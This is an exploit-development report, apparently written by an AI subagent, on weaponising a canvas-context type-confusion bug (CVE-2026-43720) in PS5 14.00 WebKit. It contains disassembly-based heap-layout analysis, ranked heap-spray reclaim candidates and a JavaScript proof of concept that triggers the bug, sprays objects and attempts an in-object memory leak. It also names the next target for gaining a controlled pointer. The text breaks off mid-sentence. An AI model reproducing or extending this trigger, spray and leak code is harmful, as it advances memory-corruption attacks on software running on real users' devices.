# Subagent report — Canvas context-slot type-confusion audit (CVE-2026-43720)

Status: **read-only static analysis.** No hardware, no console, no commit, no push.
Target: `dump/libSceNKWebKit.sprx`, PS5 14.00 WebKit (`Neko.1400`, WebKit-7616.1.27.211.1).
This is the follow-up to `research/subagent_canvas_alias_confusion.md`; that file is
not modified.

Conventions (re-verified from the ELF program headers): for the code/RO/RW LOADs,
**file offset = RVA + 0x4000**. The data LOAD uses `file = RVA − 0x24000`; nothing
below needs it. All RVAs below are code unless marked RO/RW.

Tags: **PROVEN** = re-derived from the bytes here. **INFERRED** = follows from
source + the proven parts. **HYPOTHESIS** = plausible, needs the named check.

---

## 1. Short verdict

1. **The bucket is real and untyped.** The freed `CanvasRenderingContext2D`
   (`0x2c8`, `fastMalloc` at `0x325e70`, `fastFree` at `0xd6260`) is a bmalloc
   class-`0x43` chunk covering requests **`0x2c1..0x300`**. A foreign WebCore
   allocation in that window can reclaim the slot. This is not a per-type
   allocator; the earlier report's correction stands.
2. **The two `0x2c8` non-context sites are the `ResourceHandle` family, not
   "data/blob URL factories".** `0x5e22d0`/`0x5e55c0` are resource-handle
   creation paths that dispatch built-in scheme constructors (`data`, `blob`,
   `ftp`, `ftps`) and otherwise allocate a platform resource handle at
   `0x2c8` via ctor `0x42dad0`. The class has two vtables
   (`0x31937b8` / `0x3193858`), a `ResourceHandle*` back-pointer at `+0x08`,
   and HTTP strings (`HTTP/0.9`, `set-cookie`, `GET/POST`). It is created for
   network/subresource loads.
3. **The slot can be reclaimed cross-type, but no candidate gives a controlled
   pointer at the offsets the stale wrapper consumes.** The leading candidates
   *zero* the critical fields: `+0x20` (`m_canvas`) is zeroed by the `0x2e8`
   JSC compiler object and by the `0x2c8` resource handle; `+0x70` is zeroed
   by both as well. `+0x7c` is not attacker-controlled (it lies inside the
   `+0x78` member of the resource handle). The `0x2d8`/`0x300` helpers leave
   `+0x70/+0x7c` stale but are weaker on class/timing. There is therefore **no
   controlled vtable call and no arbitrary read/write** from this lane with the
   mapped candidates.
4. **What *is* available:** a deterministic, non-crashing **type-confusion
   discriminator** via `inner.getContextAttributes()` (`+0x2c0`, 8 bytes), a
   type-confusion **DoS/crash** via `inner.canvas`/`inner.fillStyle`/
   `inner.getTransform()` when the candidate zeroed the state metadata, and a
   plausible **48-byte in-object stale read** for candidates that leave
   `+0x70/+0x7c` untouched (`0x2d8`, `0x300`). The latter is INFERRED.
5. **The GC deref is not the cleaner signal; it is the crash signal.** The
   wrapper finalizer's `deref()` reads `+0x20` and makes a virtual call through
   it. With the leading candidates `+0x20` is null or a mangled JSC field, so
   the result is a null/garbage fault, not a controlled call. The clean
   non-crashing signal is `getContextAttributes()`.

**Lane status:** context-slot *type confusion* is PROVEN mechanically (same
size class); the **controlled-primitive** version is **closed for the 14-site
census** with the named blocker "no JS-reachable `0x43` object in the census
stores an attacker-controlled pointer at `+0x20` or `+0x70/+0x7c` at reclaim
time." The remaining useful outcome is a random/partial info leak (0x2d8/0x300)
or a reliable crash.

---

## 2. Bucket census — all immediate-size `fastMalloc` sites in `0x2c1..0x300`

Scan: all direct `call 0x325e70`, take the nearest preceding
`mov edi, imm32` / `mov rdi, imm32`, reject sites with a closer overwrite.
Result: **14 sites** (including the canvas context). Sizes are the requested
bytes, not the rounded chunk.

| # | site RVA (file) | size | owning function | callers / strings | class / reach |
|---:|---:|---:|---|---|---|
| 1 | `0x198de2` (`0x19cde2`) | `0x2e0` | `0x198d60` | many; stores into `[parent+0x508]`; ctor `0x18c9220` | unknown internal (JSC/VM-like); not obviously JS |
| 2 | `0x41e7eb` (`0x4227eb`) | `0x2d0` | `0x41e7c0` | `full_browsing_session_resourceLog.plist`, `CompletionHandler.h` | system-logging object; not JS |
| 3 | `0x43c7f4` (`0x4407f4`) | `0x300` | `0x43c790` | `ObjectIdentifier.h`; ctor `0x14920` | painting/graphics object; painting thread |
| 4 | `0x5e2323` (`0x5e6323`) | `0x2c8` | `0x5e22d0` | `data`, `ftp`, `ftps`; callers CORS preflight `0x5d2950`, redirect `0x633a00` | **`ResourceHandle` family**; fetch/subresource |
| 5 | `0x5e5c17` (`0x5e9c17`) | `0x2c8` | `0x5e55c0` | `blob`; callers `0x6171aa`, `0x65c951`, `0x6a49b5` | **`ResourceHandle` family**; blob/redirect path |
| 6 | `0x5f2896` (`0x5f6896`) | `0x2f8` | `0x5f25c0` | `com.apple.WebKit.NetworkProcess.WatchDogQueue` | network watchdog; not JS |
| 7 | `0x9f1841` (`0x9f5841`) | `0x2e8` | `0x9f0600` | ctor `0xa02350`; "Compiled # instructions", "into bytecode" | **JSC bytecode/compiler object**; eval |
| 8 | `0xc5e0bb` (`0xc620bb`) | `0x2e8` | `0xc5e070` | same bytecode strings | JSC compiler; eval |
| 9 | `0xc5e3bb` (`0xc623bb`) | `0x2e8` | `0xc5e370` | same | JSC compiler; eval |
| 10 | `0xc5e7eb` (`0xc627eb`) | `0x2e8` | `0xc5e7a0` | parser keywords (`catch`, `await`, `const`) | JSC parser/compiler; eval |
| 11 | `0x109283a` (`0x109683a`) | `0x300` | `0x10927b0` | wrapper ctor `0x14920`; caller `0x1087280` → `PaintingThread` | **painting object**; painting thread |
| 12 | `0x1fdd791` (`0x1fe1791`) | `0x2c8` | `0x1fdd780` | caller `getContext` | **the canvas context** (baseline) |
| 13 | `0x25ae408` (`0x25b2408`) | `0x2d8` | `0x25ae300` | ctor `0x25ef890`; callers incl. a `getContext`-adjacent canvas dispatch `0x1ece910` (`webgpu`/`bitmaprenderer`), style/text paths | **`0x2d8` WebCore helper**; canvas/style/text |
| 14 | `0x2a766a9` (`0x2aa66a9`) | `0x2d0` | `0x2a764f0` | ctor vtable `0x31bddc0`; callers `0xebb52`, `0x2a690cf` | unknown WebCore object; not mapped |

Notes:

* The census is *immediate-size* direct `fastMalloc` calls. A class whose
  `operator new` is emitted out-of-line, or whose size is computed, would be
  missed; the 14 are the sites that are provably in the bucket.
* The bmalloc class math at `0x2ab0b60` gives class `0x43` for
  `0x2c1..0x300` (evaluated; see the previous report §5). A request for
  `0x2d8`, `0x2e0`, `0x2e8`, `0x2f8`, or `0x300` reclaims the same
  free-list as the `0x2c8` context.

---

## 3. Verification of the two `0x2c8` sites and ctor `0x42dad0`

### 3.1 The create paths

`0x5e22d0` (file `0x5e62d0`) — called from the CORS-preflight function
`0x5d2950` (call site `0x5d315d`) and the redirect function `0x633a00` (call
site `0x63427f`):

```
005e22d0  push rbp ...                     ; sret RefPtr out, args: source, parent, request
005e22ee  call 0x236b40                    ; get the URL/scheme String
005e22f3  lea rsi, "data"
005e2307  call 0x35d230                    ; scheme == "data"?
005e230e  je 0x5e2323                      ; no -> allocate the 0x2c8 handle
005e231c  call 0x40e140                    ; yes -> data builtin constructor
005e2323  bf c8 02 00 00                  ; mov edi, 0x2c8
005e2328  call 0x325e70                    ; fastMalloc
005e232d  mov rdi, rax
005e233c  call 0x42dad0                    ; construct
```

`0x5e55c0` (file `0x5e95c0`) is the blob/redirect variant; it checks `"blob"`
first (creates a `0x1f0` blob loader), then `"data"`, then falls through to
the same `0x2c8` allocation at `0x5e5c17` and ctor `0x42dad0` at `0x5e5c30`.

The ctor `0x42dad0` (file `0x431ad0`) calls the base constructor
`0x5e2360` (file `0x5e6360`) with the same object and then copies request
fields into the derived part:

```
0042daeb  lea r14, [rcx+0x38]
0042dafd  movzx r8d, byte [rcx+0xfa]
0042db05  movzx r9d, byte [rcx+0xfc]
0042db0d  movzx eax, byte [rcx+0xfe]
0042db1a  call 0x5e2360                    ; base ResourceHandleInternal ctor
0042db20  lea rax, [0x31937b8]             ; derived primary vtable
0042db26  lea rcx, [0x3193858]             ; secondary vtable
0042db2d  mov [rbx], rax
0042db30  mov [rbx+0x150], rcx
0042db37  vmovups xmm0, [r15+0x10]
0042db3d  vmovups [rbx+0x158], xmm0
...
0042dbc3  mov word [rbx+0x2c0], 0
```

### 3.2 The base constructor `0x5e2360` (file `0x5e6360`)

This is the load-bearing layout evidence:

```
005e237c  bf 20 00 00 00            mov edi, 0x20              ; sizeof(ResourceHandle)
005e2391  call 0x325e70              ; allocate the 0x20 companion
005e239d  mov byte [rax], 0
005e23a0  mov qword [rax+8], 1       ; refcount = 1
005e23a8  mov qword [rax+0x10], 0    ; unique_ptr d
005e23b0  mov qword [rax+0x18], rbx  ; companion -> internal back-pointer
005e23b4  mov [rbx+8], rax           ; internal +0x08 = ResourceHandle*
005e23c2  mov [rbx], 0x3193a78       ; base vtable (construction phase)
005e2420  c5 fc 11 43 20            vmovups [rbx+0x20], ymm0   ; zero 0x20..0x40
005e2465  48 c7 43 70 00 00 00 00   mov qword [rbx+0x70], 0
```

So the `0x2c8` object is a **resource-handle internal / platform handle**:

| offset | field | evidence |
|---:|---|---|
| `+0x00` | primary vtable | base `0x3193a78` during construction; final `0x31937b8` |
| `+0x08` | `ResourceHandle*` (the 0x20 companion) | `mov [rbx+8], rax` @ `0x5e23b4` |
| `+0x10` | `RefPtr` (context/loader state) | set @ `0x5e2414`; destroyed by base dtor `0x5e2770` |
| `+0x18` | raw pointer (client/context) | `mov [rbx+0x18], r12` @ `0x5e2418` |
| `+0x20..+0x40` | zeroed 32 bytes | `vmovups [rbx+0x20], ymm0` @ `0x5e2420` |
| `+0x40` | member from request | `mov [rbx+0x40], rax` @ `0x5e2438` |
| `+0x48` | constructed member | `lea rdi,[rbx+0x48]; call 0x21d90` |
| `+0x60` | byte | `mov [rbx+0x60], al` |
| `+0x68` | member | `mov [rbx+0x68], rax` |
| `+0x70` | **qword zero** | `mov qword [rbx+0x70], 0` @ `0x5e2465`; `+0x70` is the buffer pointer |
| `+0x78` | constructed member | `lea rdi,[rbx+0x78]; call 0x42e450`; `+0x7c` is inside this member, not attacker-controlled |
| `+0x150` | secondary vtable | `mov [rbx+0x150], 0x3193858` |
| `+0x158...` | derived request/options | `vmovups [rbx+0x158], ...` etc. |
| `+0x2c0` | zero word | `mov word [rbx+0x2c0], 0` @ `0x42dbc3` |
| `+0x2c8` | end of allocation | requested size `0x2c8` |

The vtables resolve (RELA) to:

| vtable RVA | slot 0 / +8 | note |
|---|---|---|
| `0x31937b8` | `0x42e5c0` (D1) / `0x42e780` (D0) | derived network handle |
| `0x3193a78` | `0x5e2770` (D1) | base handle; the base-handle code references `HTTP/0.9` / `Cancelled load from '...'` |
| `0x3193858` | `0x4330a0` / `0x4330f0` | 7-slot secondary (auth-client-like) |

The class identity is **`WebCore::ResourceHandle` + `ResourceHandleInternal`
family (platform variant)**. The string/vtable evidence (`set-cookie`,
`GET/POST/Content-Type`, `HTTP/0.9`, `ftp`/`ftps`, `RCVD`-style auth slots) and
the `ResourceHandle*` companion at `+0x08` are decisive; the exact Sony
subclass name is **INFERRED**, because the layout differs from upstream
`ResourceHandleInternal`.

**Reachability caveat:** in WebKit2 these objects live in the resource/network
path, which may be the **NetworkProcess**, not the WebContent process that owns
the canvas context. This binary contains WebKit code (`WebResourceLoader`
strings), so the class is in the module, but it is **not proven** that a
WebContent `fetch`/subresource allocation runs in the WebContent heap. Treat
this candidate's reachability as **INFERRED/uncertain**.

### 3.3 Ranked reclaim candidates (relative to the CVE trigger)

Ranking is by (a) same-process WebContent reach and synchronous/sprayable
timing, then (b) whether the object leaves a useful value at the offsets the
stale wrapper consumes.

| rank | candidate (site / ctor) | size | reach & timing | consumed fields after reclaim | best outcome |
|---:|---|---:|---|---|---|
| **1** | **JSC bytecode/compiler object** (`0x9f1841` / `0xa02350`; also `0xc5e0xx`) | `0x2e8` | `eval('1+'+unique)` / script compile, **synchronous**, WebContent; cheap spray | `+0x20` = `0x78_xxxxxx` (mangled), `+0x70..+0x90` zeroed (`+0x7c=0`), `+0x2c0` partially set by the ctor (not the context's sentinel) | clean `getContextAttributes()` discriminator; `canvas`/`fillStyle`/`getTransform` crash; no leak |
| **2** | **`0x2d8` WebCore helper** (`0x25ae408` / `0x25ef890`) | `0x2d8` | getContext-adjacent / style / text paths; forceable with `getComputedStyle`/`offsetHeight`; WebContent | `+0x70/+0x7c` **not written** → stale `self+0x80` / `1`; `+0x2c0..+0x2d0` zeroed; `+0xa0/+0xa8` zeroed | 48-byte in-object read at `+0xf0..0x120` via `getTransform()` (INFERRED); class name/reach inferred |
| **3** | **`ResourceHandle` family** (`0x5e2323`/`0x5e5c17` / `0x42dad0`) | `0x2c8` | `fetch`/XHR/subresource, CORS preflight/redirect; asynchronous; **NetworkProcess vs WebContent uncertain** | `+0x20..+0x40` zeroed, `+0x70` zero, `+0x7c` inside `+0x78` member, `+0x2c0` zero | valid C++ vtable at `+0x00`, but the consumed fields are zero → discriminator/crash; process caveat |
| **4** | **`0x300` painting object** (`0x109283a` / `0x14920`) | `0x300` | `PaintingThread` (`0x1087280`), not the JS thread | `+0x70/+0x7c` likely stale (ctor sets only `+0x2d0`); `+0x2c0` unknown | possible in-object leak if the painting thread reuses the chunk; timing/thread caveat |
| **5** | `0x2e0` (`0x198de2`), `0x2d0` (`0x2a766a9`), `0x2d0` syslog, `0x2f8` watchdog | — | not clearly JS / system-logging / watchdog / unknown | `0x2e0` sets `+0x78` qword zero; `0x2d0` sets `+0x70`/`+0x78` pointers | no useful candidate; keep as background |

The ranking is why the oracle in §9 uses `eval` as the primary foreign spray
(rank 1, deterministic, synchronous) and `getComputedStyle`/`offsetHeight` as
the rank-2 leak spray. The `fetch` spray (rank 3) should only be used after a
process check.

---

## 4. The `0x2d8` helper (site `0x25ae408`) — the best candidate that preserves `+0x70`

This is the most interesting *leak* candidate, though its class identity is
weaker. It is allocated in `0x25ae300` and constructed by `0x25ef890`
(file `0x25f3890`).

```
025ae3f9? ... (allocate)
025ae408  bf d8 02 00 00         mov edi, 0x2d8
025ae40d  call 0x325e70
025ae41e  call 0x25ef890           ; construct
```

Ctor `0x25ef890`:

```
025ef8a2  call 0x2500a90           ; base ctor
025ef8bb  mov [rbx], 0x31ed5a0     ; derived vtable
025ef8be  call 0x24a43d0           ; construct member at +0xc8
025ef9fb  c5 f8 11 83 c0 02 00 00  vmovups [rbx+0x2c0], xmm0  ; zero settings +0x2c0..+0x2d0
025efa03  mov dword [rbx+0x2d0], 0
```

Base ctor `0x2500a90` zeroes `[rbx+0x90..+0xb0]` and `[rbx+0xa8..+0xc8]`
(`vmovups [rax],ymm0` / `[rax+0x18],ymm0` with `rax=rbx+0x90`). It does **not**
write `+0x70` or `+0x7c`. The derived ctor does not write them either (stores
seen: `+0x18`, `+0x148`, `+0x150`, `+0x158`, `+0x160`, `+0x168`, `+0x170..`,
`+0x1c8`, `+0x1d0`, `+0x1d8`, `+0x1e8`, `+0x1f8..+0x270`, `+0x290`,
`+0x298`, `+0x2a4`, `+0x2ac`, `+0x2b4`, `+0x2c0`).

Consequence: if the freed canvas context's chunk is reclaimed by this object,
the stale `m_stateStack` metadata at `+0x70`/`+0x7c` is **not overwritten**:
`+0x70 = self+0x80`, `+0x7c = 1` from the context constructor (see the previous
report). `inner.getTransform()` then computes `state = obj+0x80` and reads the
6 doubles at `state+0x70 = obj+0xf0..0x120` — an **in-object 48-byte read**
returned to JS as a `DOMMatrix`. `inner.lineWidth`/`inner.globalAlpha` similarly
read `obj+0xb0`/`obj+0xe0`. `inner.fillStyle` is *not* safe: the base ctor
zeroes `+0xa0/+0xa8`, so the tag is `0` and the getter calls
`std::__throw_bad_variant_access` (`0x42d2a0`).

Reachability: `0x25ae300` is called from many WebCore paths, including a
`getContext`-adjacent canvas dispatch (`0x1ece910`, strings
`webgpu`/`bitmaprenderer`), style/text paths, and `0x1ee5cf0`/`0x1ef6420`. It
is a WebContent object and can be forced synchronously by a canvas error path,
style/text operation, or `getComputedStyle`. The exact class is **INFERRED**;
the vtable functions reference Inspector/render-tree strings, so it may be an
Inspector/DOM helper rather than a style resolver. Its value here is the
**layout property** (it leaves `+0x70/+0x7c` untouched), not a confirmed class
name.

---

## 5. The JSC `0x2e8` compiler object (best timing; fields zeroed)

Sites `0x9f1841`, `0xc5e0bb`, `0xc5e3bb`, `0xc5e7eb`. Ctor
`0xa02350` (file `0xa06350`) is representative:

```
00a02373  mov edi, 0x108              ; inner allocation (not the 0x2e8 object)
00a02472  vmovups [r15], xmm1
00a02477  mov qword [r15+0xd], 0
00a0247f  mov qword [r15+0x18], r14
00a02483  mov byte [r15+0x20], 0      ; +0x20 low byte = 0
00a02488  mov dword [r15+0x24], 0x78  ; +0x24 = 0x78 -> qword +0x20 = 0x78_xx_xx_xx
00a0252d  vmovups [r15+0x70], ymm0    ; zero 0x70..0x90  (kills stale state ptr/size)
00a02533  vmovups [r15+0x88], ymm0    ; zero 0x88..0xa8  (kills fillStyle tag/payload)
00a0263f  mov word [r15+0x2c0], 0     ; zero settings-ish word
```

So for this candidate:

* `inner.getContextAttributes()` (`+0x2c0`) returns the JSC ctor's settings-ish
  bits (the ctor zeroes the word at `+0x2c0` then fills `+0x2c2..+0x2c7` from
  `al`/`dil`; not the context's sentinel) — safe discriminator, not a pointer.
* `inner.canvas` (`+0x20`) sees the mangled `0x78xx...` value — crash.
* `inner.fillStyle`/`getTransform` see `+0x7c = 0` → the getter's
  `test rax,rax; je` path reaches `int3` (`0x1ff19d1` / equivalent) — crash.
* The GC deref (`+0x20`) is a non-canonical pointer — crash.

Timing: `eval('1+' + unique)` (`UnlinkedCodeBlock`/`CodeBlock` creation)
compiles synchronously on the main thread and is a cheap spray. This is the
best **reclaim/timing** candidate, but it gives no controlled data.

---

## 6. Consumed-offset table (which Canvas method reads what)

| Canvas call on the stale wrapper | offset(s) read/written | consequence with a foreign object |
|---|---:|---|
| `inner.getContextAttributes()` | `+0x2c0` (8-byte `m_settings`) | **safe**: binding does `add rdx,0x2c0; call 0x1192a90` (`0x11932ee`); returns the foreign word as a settings dictionary. This is the clean type discriminator. |
| `inner.canvas` | `+0x20` (`m_canvas`) | wraps the pointer as `HTMLCanvasElement`; null → crash; a valid foreign C++ pointer → type-confused JS object (potential pointer exposure, not a controlled read). |
| `inner.fillStyle` / `inner.strokeStyle` | `+0x7c` (size), `+0x70` (buffer), then `state+0x28` tag / `state+0x20` payload | if size 0 → `ud2`; if buffer/tag valid → RefPtr copy (`inc dword [payload]`) or `bad_variant_access` abort. Zeroed by JSC/resource-handle candidates. |
| `inner.getTransform()` | `+0x7c`, `+0x70`, then 6 doubles at `state+0x70` | if `+0x70/+0x7c` are the stale context values (`self+0x80`, `1`), returns 48 bytes of the foreign object at `+0xf0..0x120` (0x2d8/0x300 candidates; INFERRED). JSC: size 0 → `ud2`. Resource handle: `+0x70=0`, size from the `+0x78` member → low-address fault / `ud2`. |
| `inner.lineWidth` / `inner.globalAlpha` | same state pointer; `state+0x30` / `state+0x60` | in-object double read if `+0x70/+0x7c` are stale; otherwise crash. |
| `inner.translate/scale/setTransform/...` | `+0x20` first (`drawingContext()`), then state write | m_canvas virtual call first; foreign/null `+0x20` → crash before any state write. |
| wrapper finalizer (`Ref` drop) | `+0x20`, then `derefCanvasBase()` via `[m_canvas]` vtable | null/garbage fault for the mapped candidates; a valid foreign polymorphic object would give a **confused** (not controlled) virtual call at the CanvasBase `derefCanvasBase` slot (source/ABI: `+0x10` ref, `+0x18` deref, INFERRED). |
| `wrapped.ref()` on wrapper creation | `+0x20` | same as deref, but rarer. |

The exact `derefCanvasBase` slot was not located out-of-line in the binary
(the wrapper path is inlined/merged); the **offset `+0x20` is PROVEN**, the
slot `+0x18` is INFERRED from `CanvasBase`'s declaration order.

The `getTransform()`/`lineWidth`/`globalAlpha` consumers are source-level
(`state()` = `m_stateStack.last()`); the identical `+0x7c` size / `+0x70`
buffer / `imul 0x1c0` arithmetic is PROVEN in `fillStyle()` at
`0x1ff195a..0x1ff1975`. The `fillStyle`/`strokeStyle` reads are PROVEN end to
end; the `getTransform` transform read at `state+0x70` is source-derived.

---

## 7. First use vs GC deref

* The JS bindings for `getContextAttributes`, `fillStyle`, `getTransform`,
  `lineWidth`, `globalAlpha` are **non-virtual** C++ method calls. They do not
  touch the context's own vtable. The first *virtual* call on the foreign
  object is either through `m_canvas` (`+0x20`) in a drawing method, or through
  the GC finalizer's `deref()`.
* `getContextAttributes()` is therefore the **only safe first use**: it reads
  `+0x2c0` and returns a dictionary. It cannot crash on a foreign object.
* `inner.canvas` is the first pointer-consuming use; it either null-crashes or
  wraps a foreign pointer as `HTMLCanvasElement` (type-confused JS object).
* `inner.fillStyle`/`getTransform` are the first state-consuming uses; the
  JSC candidate zeroes `+0x70..+0x90` (size 0 → `ud2`), the resource-handle
  candidate zeroes the buffer `+0x70` and leaves `+0x7c` inside its `+0x78`
  member (low-address fault), and only the `0x2d8`/`0x300` helpers preserve the
  stale self-pointer and give the 48-byte in-object read.
* The **GC deref is the crash signal**, not the clean one. It can only be a
  "controlled" call if `+0x20` is a valid polymorphic object whose slot
  `+0x18` happens to be useful; the mapped candidates give null/mangled
  pointers.
* `is2dBase()` / `is2d()` / `isPlaceholder()` are **not consumed by the stale
  wrapper's public methods**. They are virtuals on the context vtable
  (`0x3186cf8`: slots `+0x10`/`+0x18` = `0x351b0` `mov al,1; ret` for
  `is2dBase`/`is2d`; `+0x48`/`+0x50` = `0x5b90` false stubs for
  `isBitmapRenderer`/`isPlaceholder`), and the only caller in this path is
  `HTMLCanvasElement::getContext`, which dispatches them on the canvas's
  legitimate `m_context` **B**, not on the stale A. PROVEN call sites in
  `getContext`: `ff 50 50` @ `0x1eced21` (`isPlaceholder`),
  `ff 50 18` @ `0x1eceded` (`is2d`), `ff 50 48` @ `0x1eceef3`
  (`isBitmapRenderer`). A foreign object at A does not get its vtable slots
  `+0x10/+0x18/+0x48/+0x50` dispatched unless the exploit calls a method that
  explicitly asks `is2d`/`isPlaceholder` on `inner` (none of the bindings do).
  `ref()`/`deref()` are the relevant non-virtual forwarders, and they both read
  `+0x20`.

---

## 8. PROVEN vs INFERRED

**PROVEN (bytes):**

* `0x2c8` context is freed into bmalloc class `0x43` (`0x2c1..0x300`);
  `fastMalloc`/`fastFree` evidence from the previous report still holds.
* 14 immediate-size sites in the bucket, with the sizes/functions/callers in
  §2.
* `0x5e22d0`/`0x5e55c0` dispatch `data`/`blob`/`ftp` and allocate `0x2c8`
  via ctor `0x42dad0`; the base ctor `0x5e2360` allocates the `0x20`
  `ResourceHandle` companion, stores it at `+0x08`, sets base vtable
  `0x3193a78`, zeroes `+0x20..+0x40` and `+0x70`, and the derived ctor stores
  `0x31937b8` / `0x3193858` and zeros `+0x2c0`.
* `0x2d8` ctor `0x25ef890` + base `0x2500a90` do **not** write `+0x70/+0x7c`;
  they zero `+0x90..+0xc8` and `+0x2c0..+0x2d0`.
* JSC `0x2e8` ctor `0xa02350` writes `+0x20=0`, `+0x24=0x78`, and zeroes
  `+0x70..+0x90`, `+0x88..+0xa8`; it zeroes the word at `+0x2c0` and then
  fills `+0x2c2..+0x2c7` from `al`/`dil`.
* `getContextAttributes` binding reads `wrapped+0x2c0` (`48 81 c2 c0 02 00 00`
  @ `0x11932ee`, call `0x1192a90`).
* `fillStyle()` state consumer: `8b 46 7c` (size), `48 8b 4e 70` (buffer),
  `48 69 c0 c0 01 00 00` (× `0x1c0`), `0f b6 84 01 68 fe ff ff` (tag at
  `state+0x28`) @ `0x1ff195a..0x1ff1975`.
* `setFillStyle(CanvasStyle)` writes the tagged 16-byte style at
  `state+0x20/+0x28` (`0x1fe3600`, `0x1fe39e0..0x1fe3a13`).

**INFERRED:**

* The exact upstream class of the `0x2c8` site is a Sony
  `ResourceHandle`/`ResourceHandleInternal` variant (layout differs from
  upstream).
* A WebContent `fetch`/subresource actually allocates this `0x2c8` object in
  the WebContent process (vs the NetworkProcess).
* The `0x2d8` helper is JS-triggerable synchronously from
  `getContext`/style/text paths with a controllable lifetime.
* `getTransform()` reads `+0xf0..+0x120` as six doubles for the `0x2d8`/`0x300`
  candidates (the state pointer arithmetic is proven; the surviving bytes
  depend on what those objects write after construction).
* The CanvasBase `derefCanvasBase` vtable slot is `+0x18`.

**HYPOTHESIS:**

* A `0x2d8`/`0x300` object can be groomed so that `+0xf0..0x120` contains a
  useful pointer (e.g., by freeing a pointer-bearing `0x43` chunk at that
  offset and letting the helper reuse it). This would turn the in-object read
  into a heap/pointer leak; not established statically.
* A future `0x43`-bucket WebContent object could place a `Vector`/`SharedBuffer`
  data pointer at `+0x70` whose bytes are attacker-influenced, giving a
  controlled tag/payload to `fillStyle` (arbitrary refcount increment). No
  such object is in the current 14-site census.

---

## 9. Minimal JS oracle (no hardware yet)

Goal: distinguish (A) benign same-type alias, (B) foreign reclaim with zeroed
state metadata, (C) foreign reclaim with stale state metadata (possible leak).
The probe uses only Canvas properties and one optional leak read.

```js
// --- 0. Trigger CVE-2026-43720 -------------------------------------------
const cvA = document.createElement('canvas');
cvA.width = cvA.height = 1;
let inner = null, fired = 0;
const opts = {};
Object.defineProperty(opts, 'desynchronized', {
  get() { if (++fired === 1) inner = cvA.getContext('2d'); return false; },
  enumerable: true
});
const outer = cvA.getContext('2d', opts);
report('TRIGGER fired=' + fired + ' same=' + (inner === outer));
if (inner === outer) { report('PATCHED'); return; }

// --- 1. Positive control: same-type spray --------------------------------
const spray = [];
for (let i = 0; i < 200; i++) {
  const c = document.createElement('canvas');
  c.width = c.height = 1;
  const x = c.getContext('2d', { alpha: false, desynchronized: true,
                                 colorSpace: 'display-p3' });
  // unique transform: a = 11.110011 + i*0.001
  x.setTransform(11.110011 + i * 0.001, 22.220022, 33.330033,
                 44.440044, 55.550055, 66.660066);
  spray.push({ c, x });
}
const a0 = inner.getContextAttributes();
report('CTRL alpha=' + a0.alpha + ' desync=' + a0.desynchronized +
       ' cs=' + a0.colorSpace);
// same-type: alpha=false, desync=true, cs=display-p3
// unreclaimed A: alpha=true, desync=false, cs=srgb

// --- 2. Foreign spray (choose one) --------------------------------------
// (a) JSC 0x2e8: synchronous eval spray
for (let i = 0; i < 200; i++) eval('1+' + i);
// (b) 0x2d8 helper: force style/text work
// for (let i = 0; i < 200; i++) { const d = document.createElement('div');
//   d.style.cssText = 'color:rgb(' + (i%255) + ',0,0);width:' + (i+1) + 'px';
//   document.body.appendChild(d); }
// document.body.offsetHeight;   // force synchronous style/layout
// (c) 0x2c8 resource handle: many fetch()/subresource requests (async)
// for (let i = 0; i < 200; i++) fetch('https://host/pixel?' + i, {mode:'no-cors'});

// --- 3. Safe type test (never crashes) ----------------------------------
const a1 = inner.getContextAttributes();
report('AFTER alpha=' + a1.alpha + ' desync=' + a1.desynchronized +
       ' cs=' + a1.colorSpace + ' wrf=' + a1.willReadFrequently);
// A) same-type/control: matches step 1 and a real context transform sentinel
// B/C) foreign: +0x2c0 differs from the control (resource-handle zero word;
//      JSC ctor fills +0x2c2..+0x2c7 with its own bits). Compare the whole
//      dictionary, not just alpha; if `desynchronized` is clamped, compare
//      alpha/colorSpace only.

// --- 4. Optional leak read (may abort!) ---------------------------------
// For 0x2d8/0x300, +0x70/+0x7c are stale (self+0x80 / 1) -> in-object read.
// For 0x2e8, +0x70..+0x90 is zeroed -> size 0 -> ud2 (clean crash signal).
// For 0x2c8, the buffer (+0x70) is zero; the size is inside the +0x78 member
// -> low-address fault or ud2, not a leak.
try {
  const m = inner.getTransform();
  const f = new Float64Array([m.a, m.b, m.c, m.d, m.e, m.f]);
  const u = new Uint8Array(f.buffer);
  let hex = '';
  for (let i = 0; i < u.length; i++) hex += u[i].toString(16).padStart(2,'0');
  report('LEAK ' + hex);       // look for canonical 0x0000..../0xffff.... words
} catch (e) { report('LEAK-ERR ' + e); }

// --- 5. Optional GC signal ----------------------------------------------
// Drop the spray, allocate churn (or gc() if exposed), then touch inner.
// Same-type: still coherent (a context). Foreign: m_canvas (+0x20) is
// null/mangled -> fault; a valid foreign pointer -> confused deref.
report('DONE');
```

Expected results:

| observation | meaning |
|---|---|
| `CTRL alpha=false/desync=true/cs=display-p3`, `AFTER` matches it, transform = sentinel | (A) benign same-type alias |
| `AFTER` differs from the control (any of alpha/desync/colorSpace/wrf), `LEAK-ERR`/crash | (B) foreign reclaim; `+0x2c0` is not the context's settings word (JSC partial bits or resource-handle zero), and the state metadata is zero/null |
| `AFTER` mismatches the control, `LEAK` returns 48 bytes that are not the sentinel transform | (C) foreign reclaim that preserved `+0x70/+0x7c` (0x2d8/0x300); inspect the hex for pointers |
| `inner.canvas` / `getTransform` aborts synchronously | foreign object with null/mangled `+0x20` or `+0x7c`; confirms reclaim but not control |

A **benign** result is the same-type sentinel. A **confused** result is the
settings mismatch / leaked non-sentinel bytes. A **crash** is expected for the
zeroed candidates and is itself the DoS proof.

---

## 10. Closure and next surface

**Closed (controlled primitive):** no JS-reachable `0x43`-bucket object in the
14-site census provides an attacker-controlled pointer at the offsets the stale
`CanvasRenderingContext2D*` consumes:

* `+0x00` is a valid C++ vtable only for the network/resource-handle family;
  the stale wrapper does not dispatch the context's own vtable from the safe
  methods.
* `+0x20` (`m_canvas`) is zeroed (32 bytes) by the resource-handle `0x2c8`
  ctor and mangled by the JSC `0x2e8` ctor (byte 0 + dword `0x78`); for the
  `0x2d8`/`0x300` helpers it is not initialized to an attacker value. The GC
  deref is therefore a null/garbage fault, not a controlled call.
* `+0x70` (state buffer) is zeroed by the JSC `0x2e8` and resource-handle
  `0x2c8` ctors; `+0x7c` is either zero (JSC) or inside the resource-handle
  `+0x78` member. The `0x2d8`/`0x300` helpers leave the stale self-pointer,
  which yields an **in-object 48-byte read**, not an arbitrary address.
* `+0x2c0` is an 8-bit settings word; `getContextAttributes()` exposes at most
  those bits, not a pointer.

**Named next surface:** find a WebContent `0x43`-bucket object whose
constructor stores an attacker-influenced pointer at `+0x70` (e.g., a
`Vector`/`SharedBuffer` data pointer) or at `+0x20` (a valid polymorphic
